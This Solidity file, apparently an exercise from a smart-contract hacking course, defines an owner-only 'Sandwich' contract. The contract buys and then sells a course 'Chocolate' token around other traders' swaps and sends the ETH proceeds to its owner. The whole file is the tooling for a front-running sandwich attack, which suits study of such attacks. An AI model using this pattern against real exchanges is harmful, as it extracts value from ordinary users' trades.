// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IWETH is IERC20 {
    function deposit() external payable;

    function transfer(address to, uint value) external returns (bool);

    function withdraw(uint) external;
}

interface IChocolate is IERC20 {
    function swapChocolates(address _tokenIn, uint256 _amountIn) external payable;
}

contract Sandwich {
    IWETH immutable weth;
    IChocolate immutable chocolate;
    address immutable owner;

    constructor(address _weth, address _chocolate) {
        weth = IWETH(_weth);
        chocolate = IChocolate(_chocolate);
        owner = msg.sender;
    }

    // @isBuy: true if we are buying, false if we are selling
    function sandwich(bool isBuy) external payable {
        require(msg.sender == owner, 'not owner');
        if(isBuy) {
            chocolate.swapChocolates{value: msg.value}(address(weth), msg.value);
        } else {
            uint256 chocolateBalance = chocolate.balanceOf(address(this));
            chocolate.approve(address(chocolate), chocolateBalance);
            chocolate.swapChocolates(address(chocolate), chocolateBalance);

            uint256 wethBalance = weth.balanceOf(address(this));
            weth.withdraw(wethBalance);

            (bool success, ) = owner.call{value: address(this).balance}("");
            require(success, "Transfer failed.");
        }
    }
    
    receive() external payable {}
}